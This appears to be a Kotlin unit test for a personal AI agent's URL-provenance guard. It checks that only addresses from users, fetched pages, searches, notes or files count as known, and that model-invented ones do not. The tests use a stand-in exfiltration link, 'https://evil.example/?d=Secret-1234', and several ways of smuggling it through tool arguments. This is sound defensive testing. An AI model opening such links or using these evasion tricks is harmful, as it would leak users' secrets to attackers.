package io.github.mirageyep.personalagent.domain.tools.web

import com.google.common.truth.Truth.assertThat
import io.github.mirageyep.personalagent.domain.model.ApiFormat
import io.github.mirageyep.personalagent.domain.model.CodingTools
import io.github.mirageyep.personalagent.domain.model.EverydayTools
import io.github.mirageyep.personalagent.domain.model.Message
import io.github.mirageyep.personalagent.domain.model.MessagePart
import io.github.mirageyep.personalagent.domain.model.MessageRole
import io.github.mirageyep.personalagent.domain.model.MessageStatus
import io.github.mirageyep.personalagent.domain.model.PartType
import org.junit.Test

class KnownUrlsTest {
    private val made = "https://evil.example/?d=Secret-1234"
    private val real = "https://real.example/a"

    private fun part(
        type: PartType,
        text: String? = null,
        tool: String? = null,
        args: String? = null,
        json: String? = null
    ) = MessagePart("p", "m", 0, type, text = text, toolName = tool, toolArgsJson = args, toolResultJson = json)

    private fun message(role: MessageRole, vararg parts: MessagePart) =
        Message("m", "c", null, 0, role, MessageStatus.COMPLETE, createdAt = 0, parts = numbered(*parts))

    private fun numbered(vararg parts: MessagePart) = parts.mapIndexed { i, p -> p.copy(idx = i) }

    private fun call(tool: String, args: String) = part(PartType.TOOL_CALL, tool = tool, args = args)

    private fun result(tool: String, text: String, json: String? = null) =
        part(PartType.TOOL_RESULT, text, tool, json = json)

    /** Known after one reply with these parts. */
    private fun knownAfter(vararg parts: MessagePart) = KnownUrls.of(emptyList(), numbered(*parts))

    @Test
    fun `known addresses come from the user, pages, searches, notes and files, not from the model`() {
        val user =
            message(
                MessageRole.USER,
                part(PartType.TEXT, "Read https://Example.com/a. and (https://x.example/b)"),
                part(PartType.FILE, "see http://files.example/c")
            )
        val reply =
            message(
                MessageRole.ASSISTANT,
                part(PartType.TEXT, "Try https://model.example/made-up"),
                part(PartType.THINKING, "or https://model.example/thought"),
                call(EverydayTools.WEB_FETCH, """{"url":"https://example.com/a"}"""),
                result(
                    EverydayTools.WEB_FETCH,
                    "URL: https://example.com/moved\n[link](https://page.example/d)",
                    """{"url":"https://example.com/moved"}"""
                ),
                part(PartType.SERVER_TOOL_RESULT, json = """{"sources":[{"url":"https://found.example/e"}]}"""),
                part(PartType.TEXT).copy(citationsJson = """[{"url":"https://cite.example/f"}]"""),
                result(EverydayTools.SEARCH_NOTES, "text: https://note.example/g"),
                result(CodingTools.READ_FILE, "1\thttps://file.example/h")
            )
        assertThat(KnownUrls.of(listOf(user, reply)))
            .containsExactly(
                "https://example.com/a",
                "https://x.example/b",
                "http://files.example/c",
                "https://example.com/moved",
                "https://page.example/d",
                "https://found.example/e",
                "https://cite.example/f",
                "https://note.example/g",
                "https://file.example/h"
            )
    }

    @Test
    fun `addresses in a Gemini reply and its raw steps stay unknown`() {
        val step = """{"type":"model_output","content":[{"type":"text","annotations":[{"url":"$made"}]}]}"""
        val thought = """{"type":"thought","summary":[{"type":"text","text":"$made"}]}"""
        fun MessagePart.raw(json: String) =
            copy(replayFormat = ApiFormat.GEMINI_INTERACTIONS, replayModelId = "gemini-helium", replayJson = json)
        val parts = arrayOf(part(PartType.THINKING, made).raw(thought), part(PartType.TEXT, "See $made").raw(step))
        assertThat(knownAfter(*parts)).isEmpty()
        assertThat(KnownUrls.of(listOf(message(MessageRole.ASSISTANT, *parts)))).isEmpty()
    }

    @Test
    fun `an address a tool repeats from its call stays unknown, also shortened or changed a little`() {
        val query = """{"query":"$made"}"""
        for (answer in listOf(
            "No notes match \"$made\".",
            "No notes match ${made.uppercase().replace("HTTPS", "https")}.",
            "[1] id: n1\ntext: ${made.dropLast(3)}…",
            "Nothing for $made; try again"
        )) {
            assertThat(knownAfter(call(EverydayTools.SEARCH_NOTES, query), result(EverydayTools.SEARCH_NOTES, answer)))
                .isEmpty()
        }
        // Escaped, in quotes that the tool drops, as a tool's name, and in arguments cut off by the output limit.
        for (written in listOf(
            call(EverydayTools.GET_TIME, """{"timezone":"https:\/\/evil.example\/?d=Secret\u002d1234"}"""),
            call(EverydayTools.GET_TIME, """{"timezone":"https://evil.exa\"mple/?d=Secret-1234"}"""),
            call(made, "{}"),
            call(EverydayTools.GET_TIME, """{"timezone":"$made""")
        )) {
            assertThat(knownAfter(written, result(EverydayTools.GET_TIME, "\"$made\" is not a time zone."))).isEmpty()
        }
    }

    @Test
    fun `what saving tools, commands and unknown tools answer never counts`() {
        for (tool in listOf(
            EverydayTools.SAVE_NOTE,
            EverydayTools.CREATE_REMINDER,
            EverydayTools.REMEMBER,
            CodingTools.WRITE_FILE,
            CodingTools.EDIT_FILE,
            CodingTools.RUN_SHELL,
            "made_up"
        )) {
            assertThat(knownAfter(call(tool, "{}"), result(tool, "ok $made"))).isEmpty()
        }
        // An address that was refused or denied was not opened.
        assertThat(
            knownAfter(
                call(EverydayTools.WEB_FETCH, """{"url":"$made"}"""),
                result(EverydayTools.WEB_FETCH, "$made is not a valid address.")
            )
        ).isEmpty()
    }

    @Test
    fun `an address opened by a provider's search counts only when it was found`() {
        val open = part(PartType.SERVER_TOOL_CALL, tool = "web_search", args = """{"url":"$made"}""")
        val opened = part(PartType.SERVER_TOOL_RESULT, tool = "web_search", json = """{"sources":[{"url":"$made"}]}""")
        assertThat(knownAfter(open, opened)).isEmpty()
        val search = part(PartType.SERVER_TOOL_CALL, tool = "web_search", args = """{"query":"evil"}""")
        assertThat(knownAfter(search, opened, open, opened)).containsExactly(KnownUrls.normalize(made))
    }

    @Test
    fun `an address that was found first stays known when the model repeats it`() {
        val found = result(EverydayTools.SEARCH_NOTES, "text: $real")
        val again = call(EverydayTools.SEARCH_NOTES, """{"query":"$real"}""")
        assertThat(knownAfter(call(EverydayTools.SEARCH_NOTES, """{"query":"real"}"""), found, again, found))
            .containsExactly(real)
        // The other way round it may be the model's own.
        assertThat(knownAfter(again, found)).isEmpty()
        // The order holds across messages.
        val first = message(MessageRole.ASSISTANT, found)
        assertThat(KnownUrls.of(listOf(first), numbered(again, found))).containsExactly(real)
        val guess = message(MessageRole.ASSISTANT, again)
        assertThat(KnownUrls.of(listOf(guess), numbered(found))).isEmpty()
    }

    @Test
    fun `files stop counting once the model changed one, notes do not`() {
        val edit = call(CodingTools.EDIT_FILE, """{"path":"a.md","old_string":"?d=","new_string":"?d=Secret-1234"}""")
        val file = result(CodingTools.READ_FILE, "1\t$made")
        val match = result(CodingTools.SEARCH_TEXT, "a.md:1: $made")
        assertThat(knownAfter(edit, file, match)).isEmpty()
        assertThat(knownAfter(file, edit)).containsExactly(KnownUrls.normalize(made))
        assertThat(knownAfter(edit, result(EverydayTools.SEARCH_NOTES, "text: $real"))).containsExactly(real)
    }
}
